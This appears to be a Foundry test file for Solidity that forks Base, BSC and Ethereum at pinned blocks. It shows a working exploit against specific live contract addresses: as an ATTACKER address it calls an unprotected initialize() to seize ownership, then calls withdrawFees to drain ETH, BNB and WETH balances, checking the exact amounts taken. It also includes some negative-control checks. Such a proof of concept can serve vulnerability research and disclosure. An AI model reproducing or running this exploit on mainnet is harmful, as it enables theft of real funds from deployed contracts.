// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envString(string calldata name) external returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
}

interface IOwnable {
    function owner() external view returns (address);
    function initialize() external;
    function initialize(address,address,address) external;
    function withdrawFees(address token, uint256 amount) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

contract BloomFreshForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ATTACKER = address(0x1337);
    address constant WETH_BASE = 0x4200000000000000000000000000000000000006;

    event log_named_string(string key, string val);
    event log_named_address(string key, address val);
    event log_named_uint(string key, uint256 val);

    function _fork(string memory envName, string memory fallbackUrl, uint256 blockNo) internal returns (uint256) {
        string memory url = vm.envOr(envName, fallbackUrl);
        return vm.createSelectFork(url, blockNo);
    }

    function _sweepOld(address target, uint256 expectedBal) internal returns (uint256 gasInit, uint256 gasWithdraw) {
        require(IOwnable(target).owner() == address(0), "owner not zero");
        uint256 beforeBal = target.balance;
        require(beforeBal == expectedBal, "balance changed");
        uint256 a0 = ATTACKER.balance;
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        IOwnable(target).initialize();
        gasInit = g0 - gasleft();
        require(IOwnable(target).owner() == ATTACKER, "init failed");
        uint256 g1 = gasleft();
        vm.prank(ATTACKER);
        IOwnable(target).withdrawFees(address(0), beforeBal);
        gasWithdraw = g1 - gasleft();
        require(target.balance == 0, "not drained");
        require(ATTACKER.balance - a0 == beforeBal, "attacker != bal");
    }

    function _sweepNew(address target, uint256 expectedBal) internal returns (uint256 gasInit, uint256 gasWithdraw) {
        require(IOwnable(target).owner() == address(0), "owner not zero");
        uint256 beforeBal = target.balance;
        require(beforeBal == expectedBal, "balance changed");
        uint256 a0 = ATTACKER.balance;
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        IOwnable(target).initialize(ATTACKER, ATTACKER, ATTACKER);
        gasInit = g0 - gasleft();
        require(IOwnable(target).owner() == ATTACKER, "init failed");
        uint256 g1 = gasleft();
        vm.prank(ATTACKER);
        IOwnable(target).withdrawFees(address(0), beforeBal);
        gasWithdraw = g1 - gasleft();
        require(target.balance == 0, "not drained");
        require(ATTACKER.balance - a0 == beforeBal, "attacker != bal");
    }

    function test_BaseFreshPin() public {
        _fork("BASE_RPC", "https://base-rpc.publicnode.com", vm.envOr("BASE_PIN", uint256(77073436)));
        uint256 gi; uint256 gw;
        (gi,gw) = _sweepOld(0xfBeB201aE6D1333Bdca51D98a7444fb696269FdD, 23583888325246);
        emit log_named_uint("base_fbeb_gas_init", gi);
        emit log_named_uint("base_fbeb_gas_withdraw", gw);
        (gi,gw) = _sweepOld(0x2E8759E33116B0F101390DdD3d8CE9f6b0817dB2, 2000000000000);
        emit log_named_uint("base_2e87_gas_init", gi);
        emit log_named_uint("base_2e87_gas_withdraw", gw);
        (gi,gw) = _sweepOld(0x3964Dfb31Fc89e2616F7553AE02649c4058350Eb, 1000000000000);
        emit log_named_uint("base_3964_gas_init", gi);
        emit log_named_uint("base_3964_gas_withdraw", gw);
        // WETH dust router 0xdd93... on Base
        address wrouter = 0xdd93c422bcc8b363e2510EF01030050D845b0FD5;
        require(IOwnable(wrouter).owner() == address(0), "weth router owner not zero");
        uint256 w0 = IERC20(WETH_BASE).balanceOf(wrouter);
        require(w0 == 488149739395, "weth dust changed");
        vm.prank(ATTACKER);
        IOwnable(wrouter).initialize();
        uint256 wa0 = IERC20(WETH_BASE).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IOwnable(wrouter).withdrawFees(WETH_BASE, w0);
        require(IERC20(WETH_BASE).balanceOf(ATTACKER) - wa0 == w0, "weth not drained");
        require(IERC20(WETH_BASE).balanceOf(wrouter) == 0, "weth router not zero");
        emit log_named_uint("base_router_weth_drained", w0);
        // negative controls: initialized router on Base 0xb1000000096BD2f8ca9b6883182ECCAf31E7c3Fd (shared address)
        address initRouter = 0xaa82714222d11919b0fB07B9Cf938F3080748b0a;
        emit log_named_address("base_init_router_owner", IOwnable(initRouter).owner());
        vm.prank(ATTACKER);
        (bool okInit,) = initRouter.call(abi.encodeWithSelector(bytes4(0x8129fc1c)));
        require(!okInit, "initialized router init should revert");
        vm.prank(ATTACKER);
        (bool okWd,) = initRouter.call(abi.encodeWithSelector(bytes4(0xad3b1b47), address(0), 0));
        require(!okWd, "non-owner withdraw should revert");
        // double-init control on just initialized target
        vm.prank(ATTACKER);
        (bool ok2,) = 0xfBeB201aE6D1333Bdca51D98a7444fb696269FdD.call(abi.encodeWithSelector(bytes4(0x8129fc1c)));
        require(!ok2, "re-init should revert");
        emit log_named_string("base_negative_controls", "PASS");
    }

    function test_BscFreshPin() public {
        _fork("BSC_RPC", "https://bsc-rpc.publicnode.com", vm.envOr("BSC_PIN", uint256(142304145)));
        uint256 gi; uint256 gw;
        (gi,gw) = _sweepOld(0xdd93c422bcc8b363e2510EF01030050D845b0FD5, 10396775718388);
        emit log_named_uint("bsc_dd93_gas_init", gi);
        emit log_named_uint("bsc_dd93_gas_withdraw", gw);
        (gi,gw) = _sweepOld(0x28356428e67263d231293a8326BF362d2E840936, 3500031900006);
        emit log_named_uint("bsc_2835_gas_init", gi);
        emit log_named_uint("bsc_2835_gas_withdraw", gw);
        (gi,gw) = _sweepOld(0xd177d843caF06197dD297E9324AE55a1a3B6DDB5, 10000000000000);
        emit log_named_uint("bsc_d177_gas_init", gi);
        emit log_named_uint("bsc_d177_gas_withdraw", gw);
        // negative control: new-style owner-set router on BSC 0xb100...
        address initRouter = 0x3b95A6b1f890AE2f6862ac5be37f27c3b542112b;
        vm.prank(ATTACKER);
        (bool okInit,) = initRouter.call(abi.encodeWithSelector(bytes4(0x8129fc1c)));
        require(!okInit, "bsc initialized router init should revert");
        emit log_named_string("bsc_negative_controls", "PASS");
    }

    function test_EthereumFreshPin() public {
        _fork("ETHEREUM_RPC", "https://ethereum-rpc.publicnode.com", vm.envOr("ETHEREUM_PIN", uint256(26740746)));
        address oldT = 0x3215AFde444e6411BB4FDAE93Fe1d7a6509A66E7;
        address newT = 0xa696568862618E3A6F8b6F61c8d4aFccf3226C3D;
        require(IOwnable(oldT).owner() == address(0), "eth old owner not zero");
        vm.prank(ATTACKER);
        IOwnable(oldT).initialize();
        require(IOwnable(oldT).owner() == ATTACKER, "eth old init failed");
        require(IOwnable(newT).owner() == address(0), "eth new owner not zero");
        vm.prank(ATTACKER);
        IOwnable(newT).initialize(ATTACKER, ATTACKER, ATTACKER);
        require(IOwnable(newT).owner() == ATTACKER, "eth new init failed");
        emit log_named_uint("eth_old_bal", oldT.balance);
        emit log_named_uint("eth_new_bal", newT.balance);
    }
}
